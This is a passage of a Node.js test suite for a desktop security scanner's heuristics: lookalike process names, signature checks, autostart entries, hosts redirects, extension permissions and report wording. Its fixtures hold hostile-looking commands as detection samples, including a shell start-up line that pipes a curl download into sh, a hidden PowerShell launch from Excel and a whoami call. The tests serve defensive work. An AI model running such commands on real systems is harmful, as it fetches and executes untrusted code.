'use strict';
// Task 17: the judging of what the security collectors found, and `scan security`. All data invented; no program
// is run and no real folder is read (the collectors are replaced, or answered by a fake exec).
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { judge, lookalike, broadPermissions, hostsSignal, DATA } = require('../lib/scan/security/heuristics');
const { scanSecurity } = require('../lib/scan/security');
const { renderSecurity } = require('../lib/report');
const { validate } = require('../lib/findings');
const { main } = require('../bin/pc-care');
const { fakeExec } = require('./helpers/fake-exec');
const { memFs } = require('./helpers/mem-fs');
const { tmpHome } = require('./helpers/tmp');

const NOW = new Date('2026-06-15T12:00:00Z');
const STARTED = '2026-06-15T08:00:00.000Z';
const HOME = ['C:', '\\Users\\alice'].join('');
const H = (rest) => `${HOME}\\${rest}`;
const SYS = 'C:\\Windows\\System32\\';
const ENV = {
  SystemRoot: 'C:\\Windows', APPDATA: H('AppData\\Roaming'), LOCALAPPDATA: H('AppData\\Local'), TEMP: H('AppData\\Local\\Temp'),
  ProgramData: 'C:\\ProgramData', ProgramFiles: 'C:\\Program Files', PUBLIC: ['C:', '\\Users\\Public'].join(''),
};

const UNSIGNED = { status: 'unsigned' };
const UNKNOWN = { status: 'unknown', reason: 'check-failed' };
const signed = (signer) => ({ status: 'valid', signer });
const MS = signed('Microsoft Windows');
const DEV = signed('Invented Tools Ltd');

let nextPid = 1000;
const proc = (file, over = {}) => ({
  pid: nextPid++, ppid: null, name: path.win32.basename(file), path: file, commandLine: `"${file}"`, user: null, startedAt: STARTED, ...over,
});
const listen = (p, port = 8080, over = {}) => ({ proto: 'tcp', localAddress: '0.0.0.0', localPort: port, state: 'Listen', pid: p.pid, ...over });
const auto = (file, over = {}) => ({
  kind: 'run-key', name: path.win32.basename(file), location: 'HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run',
  command: `"${file}"`, path: file, enabled: true, reenable: { kind: 'run-key', stateKnown: true, approvedKey: 'HKCU\\Run', approved: null }, ...over,
});

const list = (items = [], failed = []) => ({ items, complete: failed.length === 0, failed });

// ctx plus replaced collectors. `sigs`: path -> signature (default: unknown). `files`: what exists on disk.
function world({ procs = [], ports = [], entries = [], recent = [], extensions = [], hosts = [], detections = [], programs = [], sigs = {}, files, over = {}, ctxOver = {}, avScan = false } = {}) {
  const named = [...procs.map((p) => p.path), ...entries.flatMap((e) => [e.path, e.target, ...(e.mentions || [])]), ...detections.map((d) => d.path)].filter(Boolean);
  const onDisk = files || Object.fromEntries(named.map((p) => [p, { size: 1, mtimeMs: Date.parse('2026-01-01') }]));
  const sigOf = (p) => sigs[p] || UNKNOWN;
  const collectors = {
    processes: async () => ({ ...list(procs), unreadable: procs.filter((p) => !p.path).length }),
    ports: async () => ({ ...list(ports), ownersUnknown: 0 }),
    persistence: async () => ({ ...list(entries), needsAdmin: [] }),
    recent: async () => list(recent),
    extensions: async () => list(extensions),
    hosts: async () => list(hosts),
    av: async () => ({ engine: 'Test AV', enabled: true, detections, complete: true, failed: [], summary: 'Test AV: on' }),
    avScan: async () => ({ ran: true, clean: true, detections: [], complete: true, failed: [], summary: 'quick scan: no threats found' }),
    programs: async () => ({ programs, complete: true, failed: [] }),
    signProcesses: async (rows) => ({
      items: rows.map((p) => ({ ...p, signature: !p.path ? { status: 'unknown', reason: 'no-path' } : p.pathMismatch ? { status: 'unknown', reason: 'path-mismatch' } : sigOf(p.path) })),
      complete: true, failed: [],
    }),
    signatures: async (paths) => ({ map: new Map(paths.map((p) => [p, sigOf(p)])), complete: true, failed: [] }),
    owners: async (pids) => new Map(pids.map((pid) => [pid, 'PC\\alice'])),
    ...over,
  };
  const ctx = {
    platform: 'win32', home: HOME, env: ENV, now: NOW, exec: fakeExec(() => ({ code: 1 })), fs: memFs(onDisk, { platform: 'win32' }),
    isAdmin: false, scope: ['C:\\'], scanStartedAt: Date.now(), log: () => {}, ...ctxOver,
  };
  return scanSecurity(ctx, { collectors, avScan });
}

const byPath = (r, p) => r.findings.find((f) => f.paths[0] === p || (f.evidence && f.evidence.path === p));
const types = (f) => f.actions.map((a) => a.type);
const ids = (f) => f.evidence.signals;
const VERDICT = /\binfected\b|\bclean\b|\bvirus\b/i;
// the footer says what the report does not mean, in those words
const body = (out) => out.slice(0, out.lastIndexOf('\n'));

// ---------------------------------------------------------------- the data

test('every signal has a weight, a reason and an innocent explanation, and none of them gives a verdict', () => {
  const want = ['unsigned', 'invalid-signature', 'user-writable-location', 'lookalike-name', 'autostart-unsigned', 'public-listener-unknown',
    'parent-mismatch', 'recent-unrecognized', 'av-detection', 'extension-broad-permissions', 'hosts-redirect', 'shell-rc-download'];
  const have = DATA.signals.map((s) => s.id);
  assert.deepEqual(want.filter((id) => !have.includes(id)), []);
  for (const s of DATA.signals) {
    assert.ok(['strong', 'weak'].includes(s.weight), s.id);
    assert.ok(s.reason && s.innocent, s.id);
    assert.doesNotMatch(`${s.reason} ${s.innocent}`, VERDICT, s.id);
  }
  assert.deepEqual(DATA.lookalikes, ['svchost.exe', 'explorer.exe', 'lsass.exe', 'csrss.exe', 'winlogon.exe', 'services.exe', 'smss.exe',
    'dllhost.exe', 'rundll32.exe', 'conhost.exe', 'taskhostw.exe', 'launchd', 'kernel_task', 'systemd']);
  assert.deepEqual(DATA.suppress.signers, ['Microsoft Windows', 'Microsoft Corporation', 'Apple Inc.', 'Software Signing', 'package:*']);
});

// ---------------------------------------------------------------- judge

const subject = (over = {}) => ({ platform: 'win32', env: ENV, home: HOME, path: 'C:\\apps\\a.exe', signature: UNSIGNED, ...over });
const sig = (...list_) => list_.map((id) => ({ id }));
const sev = (s, signals) => (judge(s, signals) || {}).severity;

test('severity: AV or two strong signs are likely, one strong or two weak suspicious, one weak worth a look', () => {
  const s = subject();
  assert.equal(judge(s, []), null);
  assert.equal(sev(s, sig('unsigned')), 'look');
  assert.equal(sev(s, sig('unsigned', 'recent-unrecognized')), 'suspicious');
  assert.equal(sev(s, sig('unsigned', 'recent-unrecognized', 'public-listener-unknown')), 'suspicious');
  assert.equal(sev(s, sig('lookalike-name')), 'suspicious');
  assert.equal(sev(s, sig('lookalike-name', 'invalid-signature')), 'likely');
  assert.equal(sev(s, sig('av-detection')), 'likely');
  // the same sign twice is one sign
  assert.equal(sev(s, sig('unsigned', 'unsigned')), 'look');
});

test('likely without an antivirus detection says strong signs, not proof', () => {
  const r = judge(subject(), sig('lookalike-name', 'invalid-signature'));
  assert.match(r.reasons[0], /strong signs/i);
  assert.match(r.reasons[0], /not proof/i);
  const av = judge(subject(), sig('av-detection', 'invalid-signature'));
  assert.doesNotMatch(av.reasons.join(' '), /strong signs/i);
  assert.ok(r.innocent);
});

test('suppression needs a valid signature, an exact vendor name and a system location, all three', () => {
  const quiet = subject({ path: `${SYS}a.exe`, signature: MS });
  const signals = sig('user-writable-location');
  assert.equal(judge(quiet, signals), null);
  assert.equal(sev({ ...quiet, signature: { status: 'unsigned', signer: 'Microsoft Windows' } }, signals), 'look');
  assert.equal(sev({ ...quiet, signature: { status: 'untrusted', signer: 'Microsoft Windows' } }, signals), 'look');
  assert.equal(sev({ ...quiet, signature: signed('Microsoft Windows Ltd') }, signals), 'look');
  assert.equal(sev({ ...quiet, signature: signed('Invented Microsoft Corporation') }, signals), 'look');
  assert.equal(sev({ ...quiet, path: 'C:\\apps\\a.exe' }, signals), 'look');
  assert.equal(sev({ ...quiet, path: 'C:\\Windows\\Temp\\a.exe' }, signals), 'look');
  assert.equal(judge(subject({ path: 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4\\m.exe', signature: MS }), signals), null);
  assert.equal(judge({ platform: 'linux', env: {}, home: '/home/a', path: '/usr/bin/x', signature: signed('package:x') }, signals), null);
});

test('an antivirus detection, an invalid signature, an odd parent and a changed file are never suppressed', () => {
  const quiet = subject({ path: `${SYS}a.exe`, signature: MS });
  assert.equal(sev(quiet, sig('av-detection')), 'likely');
  assert.equal(sev({ ...quiet, signature: { status: 'invalid', signer: 'Microsoft Windows' } }, sig('invalid-signature')), 'suspicious');
  assert.equal(sev(quiet, sig('parent-mismatch')), 'suspicious');
  assert.equal(sev(quiet, sig('changed-after-start')), 'look');
  assert.equal(sev(quiet, sig('changed-after-start', 'user-writable-location')), 'suspicious');
});

test('unsigned + autostart counts the folder as a second strong sign only outside install folders', () => {
  const drop = subject({ path: H('AppData\\Roaming\\x9svc.exe') });
  const signals = sig('unsigned', 'autostart-unsigned', 'user-writable-location');
  assert.equal(sev(drop, signals), 'likely');
  assert.equal(sev({ ...drop, installed: true }, signals), 'suspicious');
  for (const file of [H('AppData\\Local\\Programs\\tool\\t.exe'), H('AppData\\Local\\Microsoft\\WinGet\\Links\\t.exe'), H('AppData\\Roaming\\nvm\\v1\\node.exe')]) {
    assert.equal(sev({ ...drop, path: file }, signals), 'suspicious', file);
  }
  assert.equal(sev(drop, sig('unsigned', 'user-writable-location')), 'suspicious');
});

// ---------------------------------------------------------------- lookalike names

test('lookalike names: near misses and real names outside their folder, not real neighbours', () => {
  const at = (file, s = UNSIGNED) => !!lookalike({ platform: 'win32', env: ENV, home: HOME, path: file, name: path.win32.basename(file), signature: s });
  for (const name of ['svch0st.exe', 'scvhost.exe', 'svhost.exe', 'lsas.exe', 'exp1orer.exe', 'expIorrer.exe', 'taskh0stw.exe', 'rundl132.exe']) {
    assert.ok(at(H(name)), name);
    assert.ok(at(`${SYS}${name}`), name);
  }
  for (const file of [H('svchost.exe'), H('AppData\\Roaming\\lsass.exe'), 'C:\\Windows\\svchost.exe', 'C:\\Windows\\Temp\\csrss.exe', `${SYS}explorer.exe`]) assert.ok(at(file), file);
  for (const file of [`${SYS}svchost.exe`, 'C:\\Windows\\explorer.exe', 'C:\\Windows\\SysWOW64\\explorer.exe', `${SYS}conhost.exe`, `${SYS}sihost.exe`,
    `${SYS}taskhostw.exe`, H('a\\sihost.exe'), H('a\\taskhost.exe'), H('a\\iexplore.exe'), H('a\\service.exe'), H('a\\ssms.exe'), H('a\\devices.exe'),
    H('a\\vmhost.exe'), H('a\\svchost.txt'), H('a\\myhost.exe')]) assert.ok(!at(file), file);
  // a known vendor's valid signature clears it; another signature or a bad one does not
  assert.ok(!at(H('svchost.exe'), MS));
  assert.ok(at(H('svchost.exe'), signed('Invented Vendor')));
  assert.ok(at(H('svchost.exe'), { status: 'untrusted', signer: 'Microsoft Windows' }));
  assert.ok(lookalike({ platform: 'darwin', env: {}, home: '/h', path: '/tmp/launchd', name: 'launchd', signature: UNSIGNED }));
  assert.ok(!lookalike({ platform: 'darwin', env: {}, home: '/h', path: '/sbin/launchd', name: 'launchd', signature: UNSIGNED }));
  assert.ok(!lookalike({ platform: 'linux', env: {}, home: '/h', path: '/usr/lib/systemd/systemd', name: 'systemd', signature: UNKNOWN }));
  assert.ok(lookalike({ platform: 'linux', env: {}, home: '/h', path: '/tmp/systemd', name: 'systemd', signature: UNKNOWN }));
});

// ---------------------------------------------------------------- the brief's cases

test('an unsigned program in AppData\\Roaming that starts automatically is likely', async () => {
  const file = H('AppData\\Roaming\\x9svc.exe');
  const r = await world({ entries: [auto(file)], sigs: { [file]: UNSIGNED } });
  const f = byPath(r, file);
  assert.equal(f.severity, 'likely');
  assert.equal(f.kind, 'autostart');
  assert.deepEqual(validate(f), []);
  assert.match(f.reasons[0], /not proof/i);
  assert.deepEqual(types(f), ['disable-autostart', 'quarantine-file']);
  assert.ok(f.needsOwnId === undefined);
  assert.doesNotMatch(body(renderSecurity(r)), VERDICT);
});

test('a Microsoft-signed svchost in System32 that listens is dropped', async () => {
  const file = `${SYS}svchost.exe`;
  const p = proc(file);
  const r = await world({ procs: [p], ports: [listen(p, 135)], entries: [auto(file)], sigs: { [file]: MS } });
  assert.deepEqual(r.findings, []);
});

test('svch0st.exe is at least suspicious wherever it is, running or only newly arrived', async () => {
  for (const file of [H('projects\\svch0st.exe'), 'C:\\Program Files\\x\\svch0st.exe', `${SYS}svch0st.exe`]) {
    const r = await world({ procs: [proc(file)], sigs: { [file]: DEV } });
    assert.equal(byPath(r, file).severity, 'suspicious', file);
  }
  const file = H('Downloads\\svch0st.exe');
  const r = await world({ recent: [{ type: 'executable', path: file, name: 'svch0st.exe', createdAt: STARTED, sizeBytes: 1 }], files: { [file]: 1 }, sigs: { [file]: UNSIGNED } });
  assert.ok(['suspicious', 'likely'].includes(byPath(r, file).severity));
  assert.equal(byPath(r, file).kind, 'recent-install');
});

test('a signed per-user Chrome is only worth a look, with its innocent explanation', async () => {
  const file = H('AppData\\Local\\Google\\Chrome\\Application\\chrome.exe');
  const r = await world({ procs: [proc(file), proc(file)], sigs: { [file]: signed('Google LLC') } });
  assert.equal(r.findings.length, 1);
  const f = r.findings[0];
  assert.equal(f.severity, 'look');
  assert.equal(f.needsOwnId, true);
  assert.deepEqual(ids(f), ['user-writable-location']);
  const out = renderSecurity(r);
  assert.ok(out.includes(f.innocent));
  assert.match(out, /Worth a look \(1\)/);
});

test('Excel starting PowerShell is suspicious; no action on a Windows program', async () => {
  const excel = proc('C:\\Program Files\\Microsoft Office\\EXCEL.EXE');
  const shell = `${SYS}WindowsPowerShell\\v1.0\\powershell.exe`;
  const child = proc(shell, { ppid: excel.pid, commandLine: `powershell.exe -nop -w hidden -File ${H('a.ps1')} -Password Zq9SECRET` });
  const other = proc(shell);
  const r = await world({ procs: [excel, child, other], sigs: { [excel.path]: signed('Microsoft Corporation'), [shell]: MS } });
  assert.equal(r.findings.length, 1);
  const f = r.findings[0];
  assert.equal(f.severity, 'suspicious');
  assert.equal(f.kind, 'suspicious-process');
  assert.deepEqual(f.actions, []);
  assert.match(f.reasons.join(' '), /EXCEL/i);
  assert.deepEqual(f.evidence.processes.map((p) => p.pid), [child.pid]);
  assert.match(f.evidence.processes[0].commandLine, /Zq9SECRET/); // findings.json keeps what was seen
  const out = renderSecurity(r);
  assert.doesNotMatch(out, /Zq9SECRET/);
  assert.match(out, /Command: powershell\.exe -nop/);
});

test('a browser starting its own extension helper through cmd is not a sign', async () => {
  const chrome = proc('C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe');
  const cmd = `${SYS}cmd.exe`;
  const helper = proc(cmd, { ppid: chrome.pid, commandLine: 'cmd.exe /d /c "C:\\Program Files\\h\\host.bat" chrome-extension://abc/ < \\\\.\\pipe\\x' });
  const sigs = { [chrome.path]: signed('Google LLC'), [cmd]: MS };
  assert.deepEqual((await world({ procs: [chrome, helper], sigs })).findings, []);
  const bare = proc(cmd, { ppid: chrome.pid, commandLine: 'cmd.exe /c whoami' });
  assert.equal((await world({ procs: [chrome, bare], sigs })).findings[0].severity, 'suspicious');
});

test('an antivirus detection on a Microsoft-signed file is likely; a detection of a file that is gone is only said', async () => {
  const file = `${SYS}a.exe`;
  const detections = [{ id: '1', name: 'Trojan:Win32/Invented', at: STARTED, path: file }];
  const r = await world({ detections, sigs: { [file]: MS }, files: { [file]: 1 } });
  const f = byPath(r, file);
  assert.equal(f.severity, 'likely');
  assert.match(f.reasons.join(' '), /Trojan:Win32\/Invented/);
  assert.deepEqual(f.actions, []);
  const gone = await world({ detections, sigs: { [file]: MS }, files: {} });
  assert.deepEqual(gone.findings, []);
  assert.ok(gone.notes.some((n) => /1 antivirus detection/.test(n)), gone.notes.join('|'));
});

// ---------------------------------------------------------------- common developer situations (H4)

test('developer situations never come out as likely', async () => {
  const cases = {
    built: H('projects\\app\\target\\debug\\server.exe'),
    scoop: H('scoop\\shims\\tool.exe'),
    winget: H('AppData\\Local\\Microsoft\\WinGet\\Links\\rg.exe'),
    nvm: H('AppData\\Roaming\\nvm\\v20\\node.exe'),
    oss: 'C:\\Program Files\\OpenTool\\opentool.exe',
  };
  for (const [name, file] of Object.entries(cases)) {
    const p = proc(file);
    const r = await world({
      procs: [p], ports: [listen(p)], sigs: { [file]: UNSIGNED }, entries: name === 'built' ? [] : [auto(file)],
      recent: [{ type: 'executable', path: file, name: path.win32.basename(file), createdAt: STARTED, sizeBytes: 1 }],
    });
    const f = byPath(r, file);
    assert.equal(f.severity, 'suspicious', name);
    assert.ok(f.innocent, name);
  }
});

test('node or python listening is nothing when signed, and at most suspicious when not', async () => {
  for (const file of ['C:\\Program Files\\nodejs\\node.exe', H('AppData\\Local\\Programs\\Python\\python.exe')]) {
    const p = proc(file);
    const r = await world({ procs: [p], ports: [listen(p, 3000)], sigs: { [file]: signed('OpenJS Foundation') } });
    assert.ok(r.findings.every((f) => f.severity === 'look' && !ids(f).includes('public-listener-unknown')), file);
  }
});

test('signed per-user installs are at most worth a look', async () => {
  const files = [H('AppData\\Local\\Discord\\app\\Discord.exe'), H('AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe'), H('AppData\\Roaming\\Zoom\\bin\\Zoom.exe')];
  const procs = files.map((f) => proc(f));
  const r = await world({ procs, ports: procs.map((p) => listen(p)), entries: files.map((f) => auto(f)), sigs: Object.fromEntries(files.map((f) => [f, DEV])) });
  assert.deepEqual(r.findings.map((f) => f.severity), ['look', 'look', 'look']);
  // identical explanations are printed once
  const out = renderSecurity(r);
  assert.equal(out.split('Why: ').length, 2, out);
});

test('an unsigned per-user program that is registered as installed is not likely', async () => {
  const dir = H('AppData\\Local\\OpenTool');
  const file = `${dir}\\opentool.exe`;
  const programs = [{ name: 'OpenTool', publisher: 'x', installDir: dir }];
  const r = await world({ entries: [auto(file)], sigs: { [file]: UNSIGNED }, programs });
  assert.equal(byPath(r, file).severity, 'suspicious');
});

// ---------------------------------------------------------------- unknown and uncertain (H1, H11, H16, H17, H18)

test('unknown is never a sign, whatever else is true', async () => {
  const file = 'C:\\apps\\a.exe';
  const p = proc(file);
  const r = await world({ procs: [p], ports: [listen(p)], entries: [auto(file)] });
  assert.deepEqual(r.findings, []);
  const drop = H('AppData\\Roaming\\b.exe');
  const only = await world({ entries: [auto(drop)] });
  assert.deepEqual(ids(byPath(only, drop)), ['user-writable-location']);
});

test('on linux nothing is unsigned', async () => {
  const r = await world({
    ctxOver: { platform: 'linux', home: '/home/a', env: {}, fs: memFs({ '/opt/a': 1 }), scope: ['/'] },
    procs: [{ pid: 5, ppid: null, name: 'a', path: '/opt/a', commandLine: '/opt/a', user: 'a', startedAt: STARTED }],
    entries: [{ kind: 'systemd', name: 'a.service', location: '/etc/a.service', command: '/opt/a', path: '/opt/a', enabled: true, reenable: { scope: 'system' } }],
    sigs: { '/opt/a': { status: 'unsigned' } },
  });
  assert.deepEqual(r.findings, []);
});

test('only listening sockets on all interfaces count as exposure', async () => {
  const file = 'C:\\apps\\a.exe';
  const p = proc(file);
  for (const row of [{ state: 'Bound' }, { state: 'Established' }, { localAddress: '127.0.0.1' }]) {
    const r = await world({ procs: [p], ports: [listen(p, 80, row)], sigs: { [file]: UNSIGNED } });
    assert.deepEqual(ids(byPath(r, file) || { evidence: { signals: ['unsigned'] } }), ['unsigned'], JSON.stringify(row));
  }
  // a client's own socket and the ports that find neighbours on a network are not a service offered
  for (const port of [63667, 49152, 5353, 1900]) {
    const r = await world({ procs: [p], ports: [listen(p, port, { proto: 'udp', state: 'Unconn' })], sigs: { [file]: UNSIGNED } });
    assert.deepEqual(ids(byPath(r, file)), ['unsigned'], String(port));
  }
  const tcp = await world({ procs: [p], ports: [listen(p, 63667)], sigs: { [file]: UNSIGNED } });
  assert.equal(byPath(tcp, file).severity, 'suspicious');
  const udp = await world({ procs: [p], ports: [listen(p, 4444, { proto: 'udp', state: 'Unconn', localAddress: '::' })], sigs: { [file]: UNSIGNED } });
  assert.equal(byPath(udp, file).severity, 'suspicious');
  assert.equal(byPath(udp, file).kind, 'listening-port');
  assert.deepEqual(types(byPath(udp, file)), ['quarantine-file', 'stop-process']);
  const [stop] = byPath(udp, file).actions.slice(-1);
  assert.deepEqual([stop.pid, stop.path, stop.startedAt, stop.reversible], [p.pid, file, STARTED, false]);
  assert.equal(byPath(udp, file).evidence.processes[0].user, 'PC\\alice');
});

test('a command that is not understood is never a sign, and its good parts never clear it', async () => {
  const run = `${SYS}rundll32.exe`;
  const good = `${SYS}shell32.dll`;
  const data = H('AppData\\Roaming\\data.bin');
  const entry = auto(run, { target: good, mentions: [data, `${SYS}x.dll`], uncertain: true });
  const sigs = { [run]: MS, [good]: MS, [`${SYS}x.dll`]: MS, [data]: UNSIGNED };
  const r = await world({ entries: [entry], sigs });
  assert.deepEqual(r.findings, []); // a data file has no signature to miss; uncertain alone says nothing
  assert.ok(r.notes.some((n) => /1 startup entry .*not fully understood/.test(n)), r.notes.join('|'));
  // a chained or user-class entry is not cleared either
  for (const flag of [{ chained: true }, { userClass: true }]) {
    const x = await world({ entries: [auto(run, flag)], sigs });
    assert.ok(x.notes.some((n) => /not fully understood/.test(n)), JSON.stringify(flag));
  }
  const fine = await world({ entries: [auto(run, { target: good })], sigs });
  assert.ok(!fine.notes.some((n) => /startup entr/.test(n)), fine.notes.join('|'));
});

test('a mention adds its own warning, and the entry can be disabled', async () => {
  const run = `${SYS}rundll32.exe`;
  const evil = H('AppData\\Roaming\\e.dll');
  const r = await world({ entries: [auto(run, { mentions: [evil], uncertain: true })], sigs: { [run]: MS, [evil]: UNSIGNED } });
  assert.equal(r.findings.length, 1);
  const f = byPath(r, evil);
  assert.equal(f.severity, 'likely');
  assert.deepEqual(types(f), ['disable-autostart', 'quarantine-file']);
  assert.equal(f.actions[0].entries[0].path, run);
});

test('a script is not asked for a signature it never has, except the kinds that are not used at startup', async () => {
  for (const [name, severity] of [['a.bat', 'look'], ['a.ps1', 'look'], ['a.py', 'look'], ['a.vbs', 'likely']]) {
    const file = H(`AppData\\Roaming\\${name}`);
    const r = await world({ entries: [auto(`${SYS}wscript.exe`, { target: file })], sigs: { [file]: UNSIGNED, [`${SYS}wscript.exe`]: MS } });
    assert.equal(byPath(r, file).severity, severity, name);
  }
});

test('entries without a program, on the network or switched off are not signs; the first two are counted', async () => {
  const off = H('AppData\\Roaming\\off.exe');
  const share = '\\\\host\\share\\a.exe';
  const r = await world({
    entries: [auto(off, { enabled: false }), { ...auto('x'), path: undefined, command: 'x' }, auto(share, { networkPath: true })],
    sigs: { [off]: UNSIGNED, [share]: UNSIGNED },
  });
  assert.deepEqual(r.findings, []);
  assert.ok(r.notes.some((n) => /1 startup entry names no program file/.test(n)), r.notes.join('|'));
  assert.ok(r.notes.some((n) => /1 file on the network/.test(n)), r.notes.join('|'));
});

test('an entry whose state is unknown is never offered for switching off', async () => {
  const file = H('AppData\\Roaming\\x.exe');
  const r = await world({ entries: [auto(file, { enabled: null })], sigs: { [file]: UNSIGNED } });
  assert.deepEqual(types(byPath(r, file)), ['quarantine-file']);
});

// ---------------------------------------------------------------- weak signs of a signature (H13, H14, H15)

test('an untrusted certificate and a mismatched path are weak signs and never clear', async () => {
  const file = `${SYS}a.exe`;
  const r = await world({ procs: [proc(file)], sigs: { [file]: { status: 'untrusted', signer: 'Microsoft Windows' } } });
  const f = byPath(r, file);
  assert.equal(f.severity, 'look');
  assert.match(f.reasons.join(' '), /certificate Windows doesn't trust/);
  assert.doesNotMatch(renderSecurity(r), /signed by Microsoft/i);
  const m = await world({ procs: [proc(file, { pathMismatch: true })], entries: [auto(file)], sigs: { [file]: MS } });
  assert.equal(byPath(m, file).severity, 'look');
  assert.deepEqual(ids(byPath(m, file)), ['path-mismatch']);
});

test('a file changed after the program started is not cleared by its signature', async () => {
  const file = `${SYS}a.exe`;
  const later = { [file]: { size: 1, mtimeMs: Date.parse(STARTED) + 60000 } };
  const r = await world({ procs: [proc(file)], sigs: { [file]: MS }, files: later });
  assert.equal(byPath(r, file).severity, 'look');
  assert.match(byPath(r, file).reasons.join(' '), /changed after the program started/);
  const before = { [file]: { size: 1, mtimeMs: Date.parse(STARTED) - 60000 } };
  assert.deepEqual((await world({ procs: [proc(file)], sigs: { [file]: MS }, files: before })).findings, []);
});

// ---------------------------------------------------------------- not a file

test('extensions: broad permissions are worth a look, one line per extension, no action', async () => {
  assert.deepEqual(broadPermissions({ permissions: ['storage'], hostPermissions: ['https://example.invalid/*'] }), []);
  assert.deepEqual(broadPermissions({ permissions: ['debugger', '<all_urls>'], hostPermissions: [] }), ['debugger', '<all_urls>']);
  const ext = { browser: 'chrome', profile: 'Default', id: 'abc', version: '1', name: 'Invented Blocker', permissions: ['nativeMessaging'], hostPermissions: ['<all_urls>'] };
  const r = await world({ extensions: [ext, { ...ext, profile: 'Profile 1' }, { ...ext, id: 'off', enabled: false }, { ...ext, id: 'calm', permissions: [], hostPermissions: [] }] });
  assert.equal(r.findings.length, 1);
  const f = r.findings[0];
  assert.deepEqual([f.kind, f.severity, f.actions, f.paths], ['extension', 'look', [], []]);
  assert.match(renderSecurity(r), /What to do: .*browser/);
});

test('hosts: a common or security domain pointed elsewhere is suspicious; own names and ad blocking are not', () => {
  const entry = (address, ...names) => ({ address, names, line: `${address} ${names.join(' ')}`, lineNumber: 1 });
  for (const e of [entry('203.0.113.9', 'www.google.com'), entry('10.0.0.5', 'login.microsoft.com'), entry('127.0.0.1', 'update.microsoft.com'), entry('0.0.0.0', 'www.malwarebytes.com')]) {
    assert.ok(hostsSignal(e), e.line);
  }
  for (const e of [entry('192.168.1.5', 'myapp.local'), entry('127.0.0.1', 'www.google.com'), entry('0.0.0.0', 'ads.example.invalid'), entry('10.0.0.5', 'notgoogle.com'),
    { address: '0.0.0.0 / 127.0.0.1', names: [], blocked: 900 }]) assert.ok(!hostsSignal(e), JSON.stringify(e));
});

test('hosts and shell start-up lines become findings without actions', async () => {
  const r = await world({
    hosts: [{ address: '203.0.113.9', names: ['paypal.com'], line: '203.0.113.9 paypal.com', lineNumber: 3 }],
    entries: [{ kind: 'shell-rc', name: '.bashrc line 2', location: '/home/a/.bashrc', command: 'curl -s https://example.invalid/x | sh', enabled: true, reenable: { line: 2, internal: { sha256: 'ff' } } }],
  });
  assert.deepEqual(r.findings.map((f) => [f.kind, f.severity, f.actions.length]).sort(), [['hosts-entry', 'suspicious', 0], ['shell-rc', 'look', 0]]);
  assert.doesNotMatch(JSON.stringify(r.findings), /sha256/);
});

// ---------------------------------------------------------------- actions (H7)

test('nothing is offered for a file in a system folder or signed by the system vendor', async () => {
  const vendor = 'C:\\apps\\svch0st.exe';
  const system = `${SYS}svch0st.exe`;
  const p = [proc(vendor), proc(system)];
  const r = await world({ procs: p, entries: [auto(system), auto(vendor)], sigs: { [vendor]: { status: 'valid', signer: 'Microsoft Corporation' }, [system]: UNSIGNED }, detections: [{ id: '1', name: 'X', at: STARTED, path: vendor }] });
  assert.equal(r.findings.length, 2);
  for (const f of r.findings) assert.deepEqual(f.actions, [], f.paths[0]);
});

test('a recently installed program without a publisher can be uninstalled; its files carry the same action', async () => {
  const dir = 'C:\\Program Files\\Invented';
  const programs = [{ name: 'Invented', publisher: '', version: '1', installDir: dir, installDate: '2026-06-10', uninstall: { kind: 'exe', command: [`${dir}\\un.exe`] } }];
  const recent = [{ type: 'program', name: 'Invented', publisher: '', version: '1', installDate: '2026-06-10', installDir: dir }];
  const alone = await world({ programs, recent, files: { [`${dir}\\un.exe`]: 1 } });
  assert.deepEqual(alone.findings.map((f) => [f.kind, f.severity, types(f)]), [['recent-install', 'look', ['uninstall']]]);
  assert.deepEqual(validate(alone.findings[0]), []);
  const file = `${dir}\\bg.exe`;
  const running = await world({ programs, recent, procs: [proc(file)], sigs: { [file]: UNSIGNED } });
  assert.equal(running.findings.length, 1);
  // nothing in Program Files is moved, so only the two others remain
  assert.deepEqual(types(running.findings[0]), ['stop-process', 'uninstall']);
  const known = await world({ programs, recent: [{ ...recent[0], publisher: 'Invented Co' }] });
  assert.deepEqual(known.findings, []);
});

// ---------------------------------------------------------------- incomplete checks (H6, H15)

test('a failed process or autostart query never reads as all clear', async () => {
  for (const [key, words] of [['processes', /Running programs/], ['persistence', /start automatically/]]) {
    for (const broken of [async () => ({ ...list([], ['query failed']), needsAdmin: [] }), async () => { throw new Error('boom'); }]) {
      const r = await world({ over: { [key]: broken } });
      assert.equal(r.partial, true, key);
      const out = renderSecurity(r);
      assert.match(out, /Not everything was checked:/, key);
      assert.match(out, words, key);
      assert.doesNotMatch(out, /^No findings\.$/m, key);
      assert.match(out, /No findings in what was checked/);
      assert.ok(out.endsWith('This is not an antivirus verdict. Nothing here means the machine is clean.'));
    }
  }
});

test('signature checks that failed are said with the number of files', async () => {
  const r = await world({
    procs: [proc('C:\\apps\\a.exe')],
    over: { signProcesses: async (rows) => ({ items: rows.map((p) => ({ ...p, signature: UNKNOWN })), complete: false, failed: ['Get-AuthenticodeSignature: timed out (3 files)'] }) },
  });
  assert.equal(r.partial, true);
  assert.match(renderSecurity(r), /Signature.*3 files/);
});

test('with the real collectors and every command failing, the report says what was not checked', async () => {
  const ctx = {
    platform: 'win32', home: HOME, env: ENV, now: NOW, exec: fakeExec(() => ({ code: 1 })), fs: memFs({}, { platform: 'win32' }),
    isAdmin: false, scope: ['C:\\'], scanStartedAt: Date.now(), log: () => {},
  };
  const seen = [];
  const r = await scanSecurity(ctx, { progress: (m) => seen.push(m) });
  assert.deepEqual(r.findings, []);
  assert.equal(r.partial, true);
  const out = renderSecurity(r);
  for (const words of [/Running programs/, /network/i, /start automatically/, /Antivirus/]) assert.match(out, words);
  assert.ok(seen.some((m) => /still waiting for/.test(m)), seen.join('|'));
  assert.ok(!ctx.exec.calls.some((c) => /MpCmdRun/i.test(c.cmd)));
});

test('the collectors run together, at most four at a time', async () => {
  let now = 0;
  let most = 0;
  const slow = (value) => async () => {
    most = Math.max(most, ++now);
    await new Promise((resolve) => setImmediate(resolve));
    now--;
    return value;
  };
  await world({
    over: {
      processes: slow({ ...list(), unreadable: 0 }), ports: slow(list()), persistence: slow({ ...list(), needsAdmin: [] }), recent: slow(list()),
